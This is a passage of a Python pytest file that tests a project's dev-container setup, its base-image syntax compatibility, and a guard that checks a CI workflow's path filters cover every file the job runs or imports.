    with pytest.raises(ArtifactPolicyError, match="failed before acquisition"):
        _launcher_selection(document, version=GITLEAKS_VERSION)


def test_setup_runs_each_step_in_order_and_announces_readiness(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from tools import devcontainer_setup, tooling_policy_gate

    order: list[str] = []
    monkeypatch.setattr(tooling_policy_gate, "host_platform_id", lambda: "linux-x86_64")
    monkeypatch.setattr(
        devcontainer_setup, "container_host_profile_id", lambda _root, platform: order.append(platform) or "profile"
    )
    monkeypatch.setattr(devcontainer_setup, "prepare_kit", lambda host, kit: order.append(f"kit:{host}:{kit.name}"))
    monkeypatch.setattr(devcontainer_setup, "sync_projects", lambda _root, _kit: order.append("sync"))
    monkeypatch.setattr(devcontainer_setup, "install_generic_tools", lambda _root, _kit: order.append("tools"))
    monkeypatch.setattr(
        devcontainer_setup, "install_git_hooks", lambda _root, _kit: order.append("hooks") or "installed"
    )
    devcontainer_setup.setup(REPO_ROOT, kit_root=tmp_path / "raes-bootstrap")
    assert order == ["linux-x86_64", "kit:profile:raes-bootstrap", "sync", "tools", "hooks"]
    output = capsys.readouterr().out
    assert output.startswith("RAES development container setup (linux-x86_64)\n")
    assert output.rstrip().endswith("full verification runs in CI/CD.")


def test_setup_verifies_generic_tools_through_the_locked_tool_environment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tools import devcontainer_setup

    calls: list[tuple[list[str], Path, dict[str, str]]] = []
    monkeypatch.setattr(
        devcontainer_setup,
        "_run",
        lambda argv, root, env: calls.append((list(argv), root, dict(env))),
    )
    kit = tmp_path / "kit"

    devcontainer_setup.install_generic_tools(REPO_ROOT, kit)

    assert calls == [
        (
            [
                str(kit / "bin" / "uv"),
                "run",
                "--project",
                "implementations/tooling/python",
                "--frozen",
                "--no-default-groups",
                "python",
                "-m",
                "tools.bootstrap_profile",
                "generic-tools",
            ],
            REPO_ROOT,
            {**os.environ, "UV_PYTHON_DOWNLOADS": "never"},
        )
    ]


def test_a_failing_setup_command_stops_setup_with_its_exit_code(tmp_path: Path) -> None:
    from tools.devcontainer_setup import DevcontainerSetupError, _run

    with pytest.raises(DevcontainerSetupError, match="exit code 3"):
        _run(["/bin/sh", "-c", "exit 3"], tmp_path, {"PATH": "/usr/bin:/bin"})
    with pytest.raises(DevcontainerSetupError, match="could not run"):
        _run([str(tmp_path / "missing-client")], tmp_path, {"PATH": "/usr/bin:/bin"})


def test_setup_installs_hooks_through_the_locked_tool_environment(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import subprocess

    from tools import devcontainer_setup

    checkout = tmp_path / "checkout"
    subprocess.run(["git", "init", "-q", str(checkout)], check=True)
    calls: list[list[str]] = []
    monkeypatch.setattr(devcontainer_setup, "_run", lambda argv, _root, _env: calls.append(list(argv)))
    kit = tmp_path / "raes-bootstrap"
    assert devcontainer_setup.install_git_hooks(checkout, kit) == "installed"
    assert calls == [
        [
            str(kit / "bin" / "uv"),
            "run",
            "--project",
            "implementations/tooling/python",
            "--frozen",
            "--no-default-groups",
            "pre-commit",
            "install",
        ]
    ]


def test_native_host_sizing_is_not_a_second_policy_schema(tmp_path: Path) -> None:
    assert not _config_refusals(tmp_path, "hostRequirements", {"gpu": True, "memory": "16gb"})


# The image runs `tools.devcontainer_setup` with the Ubuntu 24.04 python3
# (CPython 3.12) before the locked CPython 3.14 exists. The setup also runs the
# tooling policy validator script with that interpreter.
_BASE_IMAGE_RELEASE = "24.04"
_BASE_IMAGE_PYTHON = (3, 12)
_BASE_IMAGE_ENTRY_MODULES = ("tools.devcontainer_setup", "tools.check_tooling_artifact_policy")
# The setup modules import repository tooling under `tools` and
# `implementations`, and the standard-library-only shared exception and
# logging modules from the source tree (ADR-116), so the closure follows all.
_IMPORT_ROOTS = {
    "tools": REPO_ROOT,
    "implementations": REPO_ROOT,
    "raes_contracts": REPO_ROOT / "implementations" / "python" / "packages",
}


def _setup_import_closure() -> dict[str, Path]:
    """Return the repository modules that the base-image interpreter can import.

    Each key is the module path relative to its import root, the form the Ruff
    target-version table uses.
    """

    return _import_closure(_BASE_IMAGE_ENTRY_MODULES, _IMPORT_ROOTS)


def _imported_modules(module: str, path: Path, roots: dict[str, Path]) -> list[str]:
    """Return the absolute names of the modules under ``roots`` that one module imports."""

    package = module if path.name == "__init__.py" else module.rpartition(".")[0]
    found: list[str] = []
    for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
        if isinstance(node, ast.ImportFrom):
            if node.level:
                # A relative import names a module in the package of the importer, up one package for each extra dot.
                base = package.rsplit(".", node.level - 1)[0]
                target = f"{base}.{node.module}" if node.module else base
            else:
                target = node.module or ""
            if target.split(".")[0] in roots:
                found.append(target)
                found.extend(f"{target}.{alias.name}" for alias in node.names)
        elif isinstance(node, ast.Import):
            found.extend(alias.name for alias in node.names if alias.name.split(".")[0] in roots)
    return found


def _import_closure(entry_modules: tuple[str, ...], roots: dict[str, Path]) -> dict[str, Path]:
    """Follow absolute and relative imports from the entry modules across the import roots."""

    seen: dict[str, Path] = {}
    pending = list(entry_modules)
    while pending:
        module = pending.pop()
        root = roots[module.split(".")[0]]
        relative = module.replace(".", "/")
        candidates = (root / f"{relative}.py", root / relative / "__init__.py")
        path = next((candidate for candidate in candidates if candidate.is_file()), None)
        if module in seen or path is None:
            continue
        seen[module] = path
        parts = module.split(".")
        pending.extend(".".join(parts[:index]) for index in range(1, len(parts)))
        pending.extend(_imported_modules(module, path, roots))
    return {path.relative_to(roots[module.split(".")[0]]).as_posix(): path for module, path in seen.items()}


def test_container_setup_modules_parse_on_the_base_image_interpreter() -> None:
    lock = _load(ARTIFACT_LOCK_PATH)
    (base_image,) = [item for item in lock["artifacts"] if item["artifact_id"] == BASE_IMAGE_ARTIFACT_ID]
    assert base_image["version"] == _BASE_IMAGE_RELEASE
    closure = _setup_import_closure()
    assert {
        "tools/bootstrap_profile.py",
        "tools/check_tooling_artifact_policy.py",
        "raes_contracts/errors.py",
        "raes_contracts/operational_logging.py",
    } <= closure.keys()
    for relative, path in sorted(closure.items()):
        ast.parse(path.read_text(encoding="utf-8"), relative, feature_version=_BASE_IMAGE_PYTHON)


def test_lint_keeps_the_container_setup_modules_on_base_image_syntax() -> None:
    pyproject = tomllib.loads((REPO_ROOT / "implementations/python/pyproject.toml").read_text(encoding="utf-8"))
    target = "py{}{}".format(*_BASE_IMAGE_PYTHON)
    assert pyproject["tool"]["ruff"]["per-file-target-version"] == {
        f"**/{relative}": target for relative in sorted(_setup_import_closure())
    }


_BOOTSTRAP_QUALIFICATION = REPO_ROOT / ".github/workflows/bootstrap-qualification.yml"
_TEST_DIR = "implementations/python/tests"
_TESTS_ROOT = REPO_ROOT / _TEST_DIR
# Scripts that the python-compatibility lane runs against the installed distribution.
# The lane test checks this list against the lane source.
_INSTALLED_DISTRIBUTION_SCRIPTS = ("assigned_trial_inputs.py", "installed_assigned_trial_consumer.py")
# The smoke helpers read checked-in fixtures from these trees; the filters cover each tree whole.
_SMOKE_DATA_ROOTS = ("contracts/fixtures",)


def _hatch_build_hooks(table: object) -> list[str]:
    """Return the custom build-hook paths of a Hatch configuration table."""

    if not isinstance(table, dict):
        return []
    hooks = [table["hooks"]["custom"]["path"]] if "custom" in table.get("hooks", {}) else []
    return hooks + [path for key, value in table.items() if key != "hooks" for path in _hatch_build_hooks(value)]


def _qualification_job() -> tuple[dict[str, object], list[str]]:
    workflow = yaml.safe_load(_BOOTSTRAP_QUALIFICATION.read_text(encoding="utf-8"))
    triggers = workflow.get("on", workflow.get(True))
    commands = [step["run"] for step in workflow["jobs"]["generic-tool-platforms"]["steps"] if "run" in step]
    return triggers["pull_request"], commands


def _is_autouse_fixture(node: ast.FunctionDef) -> bool:
    """Return true for a fixture that pytest runs for every test of its module."""

    return any(
        isinstance(decorator, ast.Call)
        and any(keyword.arg == "autouse" and getattr(keyword.value, "value", False) for keyword in decorator.keywords)
        for decorator in node.decorator_list
    )


def _selected_test_imports(path: Path, test: str, roots: dict[str, Path]) -> list[str] | None:
    """Return the imports that a run of one module-level test executes, or None for another node.

    The run imports the module body and calls the test, its fixtures, the
    autouse fixtures and the module functions that they name.
    """

    tree = ast.parse(path.read_text(encoding="utf-8"))
    functions = {node.name: node for node in tree.body if isinstance(node, ast.FunctionDef)}
    if test not in functions:
        return None
    pending = [test]
    pending += [name for name, node in functions.items() if _is_autouse_fixture(node)]
    # A fixture named by string in a module statement, as in pytestmark = usefixtures("name"), also runs.
    module_statements = [node for node in tree.body if not isinstance(node, ast.FunctionDef)]
    pending += [
        item.value
        for statement in module_statements
        for item in ast.walk(statement)
        if isinstance(item, ast.Constant) and isinstance(item.value, str) and item.value in functions
    ]
    # The decorators of every module-level function run when the module is imported.
    decorators = [decorator for node in functions.values() for decorator in node.decorator_list]
    pending += [
        item.id
        for decorator in decorators
        for item in ast.walk(decorator)
        if isinstance(item, ast.Name) and item.id in functions
    ]
    reached: set[str] = set()
    while pending:
        name = pending.pop()
        if name in reached:
            continue
        reached.add(name)
        node = functions[name]
        pending += [argument.arg for argument in node.args.args if argument.arg in functions]
        pending += [item.id for item in ast.walk(node) if isinstance(item, ast.Name) and item.id in functions]
        # A fixture named by string, as in pytest.mark.usefixtures("name"), also runs.
        pending += [
            item.value
            for item in ast.walk(node)
            if isinstance(item, ast.Constant) and isinstance(item.value, str) and item.value in functions
        ]
    statements = [node for node in tree.body if not isinstance(node, ast.FunctionDef)]
    statements += [*decorators, *(functions[name] for name in sorted(reached))]
    found: list[str] = []
    for item in (child for statement in statements for child in ast.walk(statement)):
        if isinstance(item, ast.ImportFrom) and item.module and item.module.split(".")[0] in roots:
            found += [item.module, *(f"{item.module}.{alias.name}" for alias in item.names)]
        elif isinstance(item, ast.Import):
            found += [alias.name for alias in item.names if alias.name.split(".")[0] in roots]
    return found


def _lane_child_modules(lane: Path) -> list[str]:
    """Return the ``tools`` modules that a lane module launches as child processes with ``-m``."""

    names = {
        node.value
        for node in ast.walk(ast.parse(lane.read_text(encoding="utf-8")))
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and re.fullmatch(r"tools(\.\w+)+", node.value)
    }
    return sorted(names)


# The guard accepts only these command forms and options. Another form can run files that
# the guard does not see, so the guard reports it instead of guessing.
_UV_RUN_VALUE_OPTIONS = {"--project", "--group"}
_UV_RUN_FLAGS = {"--frozen", "--no-default-groups"}
# A -k keyword also matches marker names, so the guard requires node IDs instead.
_PYTEST_VALUE_OPTIONS = {"-m"}
_PYTEST_FLAGS = {"-q"}
_NOX_VALUE_OPTIONS = {"-f", "-s"}
_SHELL_OPERATORS = ("&&", "||", ";", "|", "$(", "`", ">", "<")


def _command_program(words: list[str]) -> tuple[str, list[str]] | None:
    """Return the program and arguments of one ``uv run`` command, or None for another command."""

    if words[:2] != ["uv", "run"]:
        return None
    index = 2
    while index < len(words) and words[index].startswith("-"):
        if words[index] in _UV_RUN_VALUE_OPTIONS:
            index += 2
        elif words[index] in _UV_RUN_FLAGS:
            index += 1
        else:
            return None
    return (words[index], words[index + 1 :]) if index < len(words) else None


def _option_value(arguments: list[str], option: str) -> str | None:
    return arguments[arguments.index(option) + 1] if option in arguments[:-1] else None


class _JobInputs:
    """The modules, entry files and installed-distribution scripts that the job runs."""

    def __init__(self, roots: dict[str, Path]) -> None:
        self.roots = roots
        self.modules: list[str] = []
        self.files: list[Path] = []
        self.installed: list[Path] = []
        self.unrecognized: list[str] = []

    def add_path(self, path: str) -> None:
        relative = Path(path).relative_to(_TEST_DIR) if Path(path).parent == Path(_TEST_DIR) else Path(path)
        self.files.append(REPO_ROOT / path)
        self.modules.append(".".join(relative.with_suffix("").parts))

    def add_nox(self, arguments: list[str], line: str) -> None:
        from tools.nox_support.config import INSTALLATION_QUALIFICATION_HARNESSES

        options = arguments[: arguments.index("--")] if "--" in arguments else arguments
        session = _option_value(options, "-s")
        noxfile = _option_value(options, "-f")
        known = all(
            option in _NOX_VALUE_OPTIONS or options[index - 1] in _NOX_VALUE_OPTIONS
            for index, option in enumerate(options)
        )
        if not known or noxfile is None or Path(noxfile) != Path("noxfile.py"):
            self.unrecognized.append(line)
        elif session == "python-compatibility":
            self.installed += [_TESTS_ROOT / name for name in _INSTALLED_DISTRIBUTION_SCRIPTS]
            self.modules += _lane_child_modules(REPO_ROOT / "tools/nox_support/compatibility_lanes.py")
        elif session in INSTALLATION_QUALIFICATION_HARNESSES:
            self.add_path(INSTALLATION_QUALIFICATION_HARNESSES[session][0])
        else:
            self.unrecognized.append(line)

    def add_pytest(self, arguments: list[str], line: str) -> None:
        values = {index + 1 for index, argument in enumerate(arguments) if argument in _PYTEST_VALUE_OPTIONS}
        options = [argument for index, argument in enumerate(arguments) if index not in values and argument[:1] == "-"]
        targets = [argument for index, argument in enumerate(arguments) if index not in values and argument[:1] != "-"]
        # A -m marker only narrows the named targets, so the targets bound what runs. Pytest applies only the
        # last -m, so a second one could deselect named tests without the guard noticing.
        if not set(options) <= _PYTEST_FLAGS | _PYTEST_VALUE_OPTIONS or arguments.count("-m") > 1:
            self.unrecognized.append(line)
            return
        for target in targets:
            # A node ID names one test in its module; the module source runs either way.
            test, _, node = target.partition("::")
            if not test.endswith(".py") or not (REPO_ROOT / test).is_file():
                self.unrecognized.append(line)
                continue
            self.files.append(REPO_ROOT / test)
            # The runner also loads each conftest.py from the repository root down to the module.
            for folder in reversed((REPO_ROOT / test).parents):
                if folder.is_relative_to(REPO_ROOT) and (folder / "conftest.py").is_file():
                    self.files.append(folder / "conftest.py")
                    self.modules += _imported_modules("conftest", folder / "conftest.py", self.roots)
            if node:
                imports = _selected_test_imports(REPO_ROOT / test, node.split("[")[0], self.roots)
                if imports is None:
                    self.unrecognized.append(line)
                    continue
                self.modules += imports
            else:
                self.modules.append(Path(test).stem)
        if not targets:
            self.unrecognized.append(line)

    def add_python(self, arguments: list[str], line: str) -> None:
        if arguments[:2] == ["-m", "pytest"]:
            self.add_pytest(arguments[2:], line)
        elif arguments[:1] == ["-m"] and len(arguments) > 1 and arguments[1].startswith("tools."):
            self.modules.append(arguments[1])
        elif arguments and arguments[0].endswith(".py"):
            self.add_path(arguments[0])
        else:
            self.unrecognized.append(line)

    def add(self, line: str) -> None:
        if any(operator in line for operator in _SHELL_OPERATORS):
            self.unrecognized.append(line)
            return
        words = shlex.split(line)
        if not words:
            return
        if words[:2] == ["uv", "sync"]:
            # A sync installs the frozen project that --project names; another option is not modelled.
            if _command_program(["uv", "run", *words[2:], "python"]) != ("python", []):
                self.unrecognized.append(line)
            return
        command = _command_program(words)
        if command is None:
            self.unrecognized.append(line)
        elif command[0] == "nox":
            self.add_nox(command[1], line)
        elif command[0] == "python":
            self.add_python(command[1], line)
        else:
            self.unrecognized.append(line)


# Environment settings that the guard models. RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY must stay "1":
# another value makes the compatibility lane run the hermetic suite instead of the smoke scripts.
_QUALIFICATION_ENVIRONMENT = {
    "PYTHONDONTWRITEBYTECODE",
    "RAES_EXPECTED_PYTHON",
    "RAES_PYTHON_CLOSURE_PROFILE",
    "RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY",
    "RAES_REQUIREMENT_UID",
    "UV_PYTHON",
    "UV_PYTHON_PLATFORM",
}
_PYTEST_SETTINGS = {"addopts", "markers", "pythonpath", "testpaths", "timeout"}


def _qualification_settings() -> list[str]:
    """Return each workflow or pytest setting of the job that the guard does not model."""

    workflow = yaml.safe_load(_BOOTSTRAP_QUALIFICATION.read_text(encoding="utf-8"))
    job = workflow["jobs"]["generic-tool-platforms"]
    scopes = [workflow.get("env", {}), job.get("env", {}), *(step.get("env", {}) for step in job["steps"])]
    unmodelled = [f"env {name}" for scope in scopes for name in scope if name not in _QUALIFICATION_ENVIRONMENT]
    unmodelled += [
        f"env RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY={scope['RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY']}"
        for scope in scopes
        if str(scope.get("RAES_PYTHON_COMPATIBILITY_SMOKE_ONLY", "1")) != "1"
    ]
    project = tomllib.loads((REPO_ROOT / "implementations/python/pyproject.toml").read_text(encoding="utf-8"))
    pytest_settings = project["tool"]["pytest"]["ini_options"]
    unmodelled += [f"pytest {name}" for name in pytest_settings if name not in _PYTEST_SETTINGS]
    # The configured addopts may only select markers; a plugin or config option could load other files.
    addopts = shlex.split(pytest_settings.get("addopts", ""))
    values = {index + 1 for index, option in enumerate(addopts) if option == "-m"}
    unmodelled += [
        f"pytest addopts {option}" for index, option in enumerate(addopts) if index not in values and option != "-m"
    ]
    return unmodelled


def _qualification_entry_points(commands: list[str], roots: dict[str, Path]) -> _JobInputs:
    """Account for every command of the job; a command the parser does not know is reported."""

    inputs = _JobInputs(roots)
    for command in commands:
        # Join shell line continuations; each remaining line is one command.
        for line in command.replace("\\\n", " ").splitlines():
            inputs.add(line.strip())
    return inputs


def test_the_installed_distribution_script_list_matches_the_compatibility_lane() -> None:
    lane = ast.parse((REPO_ROOT / "tools/nox_support/compatibility_lanes.py").read_text(encoding="utf-8"))
    scripts = {
        node.value
        for node in ast.walk(lane)
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and node.value.endswith(".py")
    }

    assert scripts == set(_INSTALLED_DISTRIBUTION_SCRIPTS)


def _uv_project_inputs(commands: list[str]) -> list[Path]:
    """Return the project file and lockfile of each frozen uv project that the job uses."""

    words = shlex.split(" ".join(commands).replace("\\\n", " "))
    projects = {REPO_ROOT / words[index + 1] for index, word in enumerate(words[:-1]) if word == "--project"}
    return [
        path for project in projects for path in (project / "pyproject.toml", project / "uv.lock") if path.is_file()
    ]


def _lane_file_inputs(lane: Path) -> list[Path]:
    """Return the checkout files that a lane module names by repository path, such as build constraints."""

    return [
        REPO_ROOT / node.value
        for node in ast.walk(ast.parse(lane.read_text(encoding="utf-8")))
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and "/" in node.value
        if (REPO_ROOT / node.value).is_file()
    ]


def _qualification_required_paths() -> tuple[set[str], _JobInputs]:
    """Return each checkout file that the pull-request job runs, imports, builds with or reads."""

    _pull_request, commands = _qualification_job()
    helpers = {path.stem: _TESTS_ROOT for path in _TESTS_ROOT.glob("*.py")}
    roots = {**_IMPORT_ROOTS, **helpers}
    inputs = _qualification_entry_points(commands, roots)
    modules = [*inputs.modules, *_imported_modules("noxfile", REPO_ROOT / "noxfile.py", _IMPORT_ROOTS)]
    required = [_BOOTSTRAP_QUALIFICATION, REPO_ROOT / "noxfile.py", REPO_ROOT / "tools" / "direct_launch.py"]
    required += [*inputs.files, *_uv_project_inputs(commands)]
    required += _import_closure(tuple(modules), roots).values()
    # An installed-distribution script reads the built packages, including their packaged contract corpus. The
    # trigger deliberately leaves installed package content out: normal CI runs the same installed smoke on
    # Linux x86-64, and the maintainer decided that a change to it does not start the other platforms. Files
    # that the job reads from the checkout trigger it: the script, its test helpers and the build inputs.
    # The policy validator also reads repository-wide data such as the dev-container files and other workflows.
    # Canonical CI runs that validator on every pull request, and the workflow policy test keeps those files out.
    scripts = {script.stem for script in inputs.installed}
    for script in inputs.installed:
        # An installed-distribution script also runs sibling helper files by path.
        tree = ast.parse(script.read_text(encoding="utf-8"))
        scripts |= {
            node.value.removesuffix(".py")
            for node in ast.walk(tree)
            if isinstance(node, ast.Constant) and isinstance(node.value, str) and node.value.endswith(".py")
        }
    smoke = list(_import_closure(tuple(sorted(scripts)), helpers).values())
    required += smoke
    # A smoke helper locates the checkout by a marker file at the repository root.
    required += [
        REPO_ROOT / node.value
        for path in smoke
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8")))
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and "/" not in node.value
        if node.value and (REPO_ROOT / node.value).is_file()
    ]
    if inputs.installed:
        required += _lane_file_inputs(REPO_ROOT / "tools/nox_support/compatibility_lanes.py")
        # The compatibility lane runs a frozen sync of the Python project before it builds.
        from tools.nox_support.config import PROJECT_ROOT

        required += [PROJECT_ROOT / "pyproject.toml", PROJECT_ROOT / "uv.lock"]
    # The compatibility lane builds the distribution, so the build hooks run from source.
    project = REPO_ROOT / "implementations/python"
    hatch = tomllib.loads((project / "pyproject.toml").read_text(encoding="utf-8"))["tool"]["hatch"]
    hooks = [project / path for path in _hatch_build_hooks(hatch)]
    required += [project / "pyproject.toml", *hooks]
    # A build hook runs from source, so its checkout-local imports run too.
    hook_roots = {**_IMPORT_ROOTS, **{hook.stem: project for hook in hooks}}
    required += _import_closure(tuple(sorted({hook.stem for hook in hooks})), hook_roots).values()
    # Hatchling selects source distribution files with the ignore files of the project and its ancestors.
    required += [folder / ".gitignore" for folder in (project, *project.parents) if folder.is_relative_to(REPO_ROOT)]
    required = [path for path in required if path.name != ".gitignore" or path.is_file()]
    # The source distribution force-includes these checkout files; the packaged corpus tree follows the package boundary.
    included = hatch["build"]["targets"]["sdist"]["force-include"]
    required += [path for path in ((project / source).resolve() for source in included) if path.is_file()]
    # The smoke helpers read checked-in fixtures; each fixture file must start the job.
    required += [path for root in _SMOKE_DATA_ROOTS for path in (REPO_ROOT / root).rglob("*") if path.is_file()]
    return {path.relative_to(REPO_ROOT).as_posix() for path in required}, inputs


def test_bootstrap_qualification_runs_when_a_file_that_its_job_runs_or_imports_changes() -> None:
    pull_request, _commands = _qualification_job()
    required, inputs = _qualification_required_paths()

    uncovered = sorted(path for path in required if not paths_match(path, list(pull_request["paths"])))

    assert inputs.unrecognized == []
    assert _qualification_settings() == []
    assert inputs.files
    assert inputs.installed
    assert {
        "implementations/tooling/python/uv.lock",
        "implementations/tooling/python/build-constraints.txt",
        "contracts/fixtures/experiment-core/experiment-evidence-record-v1/valid/reference.json",
        ".gitignore",
        "implementations/python/uv.lock",
    } <= required
    assert uncovered == []


@pytest.mark.parametrize(
    "excluded",
    [
        "implementations/tooling/python/uv.lock",
        "implementations/tooling/python/build-constraints.txt",
        "contracts/fixtures/experiment-core/experiment-evidence-record-v1/valid/reference.json",
        "tools/policy/checker_cli.py",
    ],
)
def test_a_later_exclusion_of_a_required_input_fails_the_trigger_guard(excluded: str) -> None:
    pull_request, _commands = _qualification_job()
    required, _inputs = _qualification_required_paths()
    patterns = [*pull_request["paths"], f"!{excluded}"]

    uncovered = sorted(path for path in required if not paths_match(path, patterns))

    assert uncovered == [excluded]


@pytest.mark.parametrize(
    ("target", "accounted"),
    [
        ("implementations/python/tests/test_issue_1217_bootstrap_profiles.py", True),
        (
            "implementations/python/tests/test_issue_1217_bootstrap_profiles.py"
            "::test_real_curl_keeps_tls_and_https_redirect_enforcement",
            True,
        ),
        ("implementations/python/tests/missing_module.py::test_case", False),
        ("implementations/python/tests", False),
    ],
)
def test_the_trigger_guard_accounts_for_each_pytest_target(target: str, accounted: bool) -> None:
    helpers = {path.stem: _TESTS_ROOT for path in _TESTS_ROOT.glob("*.py")}
    command = f"uv run --project implementations/tooling/python --frozen python -m pytest -q {target}"

    inputs = _qualification_entry_points([command], {**_IMPORT_ROOTS, **helpers})

    assert (inputs.unrecognized == []) is accounted
    assert (REPO_ROOT / target.partition("::")[0] in inputs.files) is accounted


_UV_PYTHON = "uv run --project implementations/tooling/python --frozen python"


@pytest.mark.parametrize(
    "command",
    [
        f"{_UV_PYTHON} tools/check_tooling_artifact_policy.py && {_UV_PYTHON} tools/check_attack_tactic_vocabulary.py",
        f"{_UV_PYTHON} -m pytest -q -p tools.pytest_shard_plugin "
        "implementations/python/tests/test_issue_1217_bootstrap_profiles.py",
        f"{_UV_PYTHON} -m pytest -q implementations/python/tests/test_issue_1220_isabelle_acquisition.py "
        "-k 'real_curl or native_tool_installation'",
        f"{_UV_PYTHON} -m pytest -q -m integration implementations/python/tests/test_issue_1220_isabelle_acquisition.py "
        "-k integration",
        f"{_UV_PYTHON} -m pytest -q implementations/python/tests/test_issue_1220_isabelle_acquisition.py::test_absent",
        f"{_UV_PYTHON} -m pytest -q -m integration "
        "implementations/python/tests/test_issue_1217_bootstrap_profiles.py::"
        "test_real_curl_keeps_tls_and_https_redirect_enforcement -m 'integration and not parametrize'",
        "uv run --with extra --frozen python tools/check_tooling_artifact_policy.py",
        "uv run --frozen nox -f noxfile.py -s local-installation-qualification --no-venv",
    ],
)
def test_the_trigger_guard_reports_a_command_form_it_cannot_account_for(command: str) -> None:
    helpers = {path.stem: _TESTS_ROOT for path in _TESTS_ROOT.glob("*.py")}

    inputs = _qualification_entry_points([command], {**_IMPORT_ROOTS, **helpers})

    assert inputs.unrecognized == [command]


def test_a_later_exclusion_removes_an_earlier_path_filter_match() -> None:
    patterns = ["tools/policy/*.py", "!tools/policy/checker_cli.py"]

    assert paths_match("tools/policy/common.py", patterns)
    assert not paths_match("tools/policy/checker_cli.py", patterns)
    assert paths_match("tools/policy/checker_cli.py", [*patterns, "tools/policy/checker_cli.py"])


def test_the_selected_test_scan_follows_an_autouse_fixture(tmp_path: Path) -> None:
    module = tmp_path / "test_autouse_probe.py"
    module.write_text(
        "import pytest\n\n"
        "@pytest.fixture(autouse=True)\n"
        "def _setup():\n"
        "    from tools import check_attack_tactic_vocabulary\n\n"
        "def test_real_curl_probe():\n"
        "    pass\n",
        encoding="utf-8",
    )

    imports = _selected_test_imports(module, "test_real_curl_probe", _IMPORT_ROOTS)

    assert imports is not None
    assert "tools" in imports
    assert "tools.check_attack_tactic_vocabulary" in imports


def test_a_node_id_requires_the_files_that_its_test_body_imports() -> None:
    target = (
        "implementations/python/tests/test_issue_1220_isabelle_acquisition.py"
        "::test_proof_evidence_binds_every_prover_admission_source"
    )
    helpers = {path.stem: _TESTS_ROOT for path in _TESTS_ROOT.glob("*.py")}
    roots = {**_IMPORT_ROOTS, **helpers}

    inputs = _qualification_entry_points([f"{_UV_PYTHON} -m pytest -q -m integration {target}"], roots)
    required = {
        path.relative_to(REPO_ROOT).as_posix() for path in _import_closure(tuple(inputs.modules), roots).values()
    }

    assert inputs.unrecognized == []
    assert "tools/check_participant_opacity_proof.py" in required


# The maintained-curl qualification runs every real-curl integration test of these modules.
_CURL_QUALIFICATION_MODULES = (
    "implementations/python/tests/test_issue_1217_bootstrap_profiles.py",
    "implementations/python/tests/test_issue_1220_isabelle_acquisition.py",
)


def _is_integration_test(node: ast.FunctionDef) -> bool:
    return any(ast.unparse(decorator) == "pytest.mark.integration" for decorator in node.decorator_list)


def test_the_curl_step_names_every_real_curl_integration_test() -> None:
    _pull_request, commands = _qualification_job()
    (curl_step,) = [command for command in commands if "pytest" in command]
    words = shlex.split(curl_step.replace("\\\n", " "))
    named = {word for word in words if "::" in word}
    expected = {
        f"{module}::{node.name}"
        for module in _CURL_QUALIFICATION_MODULES
        for node in ast.parse((REPO_ROOT / module).read_text(encoding="utf-8")).body
        if isinstance(node, ast.FunctionDef) and node.name.startswith("test_real_curl")
    }
    unmarked = {
        node.name
        for module in _CURL_QUALIFICATION_MODULES
        for node in ast.parse((REPO_ROOT / module).read_text(encoding="utf-8")).body
        if isinstance(node, ast.FunctionDef)
        and node.name.startswith("test_real_curl")
        and not _is_integration_test(node)
    }

    assert {
        module for module in _CURL_QUALIFICATION_MODULES if any(name.startswith(module) for name in expected)
    } == set(_CURL_QUALIFICATION_MODULES)
    assert named == expected
    assert unmarked == set()
    assert words.count("-m") == 2  # "python -m pytest" and one marker expression
    assert words[words.index("-m", words.index("pytest")) + 1] == "integration"


@pytest.mark.parametrize("pattern", ["!tools/policy/[a-z]*.py", "tools/?.py", "tools/{a,b}.py", "tools/a+.py"])
def test_the_path_matcher_refuses_filter_syntax_it_does_not_implement(pattern: str) -> None:
    with pytest.raises(ValueError, match="unsupported path filter syntax"):
        paths_match("tools/policy/checker_cli.py", ["tools/**", pattern])


# Exact filters that the job does not run or read from the checkout. These tests verify the
# installers and this workflow.
_QUALIFICATION_POLICY_PATHS = {
    "implementations/python/tests/test_issue_1219_verified_tool_installation.py",
    "implementations/python/tests/test_issue_1238_development_container.py",
    "implementations/python/tests/test_issue_1313_workflow_policy.py",
}


def _surplus_filters(patterns: list[str], required: set[str]) -> list[str]:
    """Return the inclusion filters that match no job input; the coverage check handles exclusions."""

    return [
        pattern
        for pattern in patterns
        if not pattern.startswith("!")
        and pattern not in _QUALIFICATION_POLICY_PATHS
        and not any(paths_match(path, [pattern]) for path in required)
    ]


def test_each_bootstrap_qualification_filter_names_a_job_input() -> None:
    pull_request, _commands = _qualification_job()
    required, _inputs = _qualification_required_paths()

    assert _surplus_filters(list(pull_request["paths"]), required) == []


def test_an_exclusion_that_keeps_every_job_input_passes_both_trigger_checks() -> None:
    pull_request, _commands = _qualification_job()
    required, _inputs = _qualification_required_paths()
    patterns = [*pull_request["paths"], "!implementations/tooling/README.md"]

    assert "implementations/tooling/README.md" not in required
    assert _surplus_filters(patterns, required) == []
    assert [path for path in required if not paths_match(path, patterns)] == []
    assert not paths_match("implementations/tooling/README.md", patterns)


def test_a_recursive_exclusion_matches_a_file_at_zero_depth() -> None:
    patterns = ["tools/direct_launch.py", "!tools/**/direct_launch.py"]

    assert paths_match("tools/direct_launch.py", ["tools/**/direct_launch.py"])
    assert paths_match("tools/a/b/direct_launch.py", ["tools/**/direct_launch.py"])
    assert not paths_match("tools/direct_launch.py", patterns)


def test_the_selected_test_scan_follows_a_fixture_named_by_a_marker(tmp_path: Path) -> None:
    module = tmp_path / "test_marker_probe.py"
    module.write_text(
        "import pytest\n\n"
        "@pytest.fixture\n"
        "def helper_state():\n"
        "    from tools import check_attack_tactic_vocabulary\n\n"
        '@pytest.mark.usefixtures("helper_state")\n'
        "def test_real_curl_probe():\n"
        "    pass\n",
        encoding="utf-8",
    )

    imports = _selected_test_imports(module, "test_real_curl_probe", _IMPORT_ROOTS)

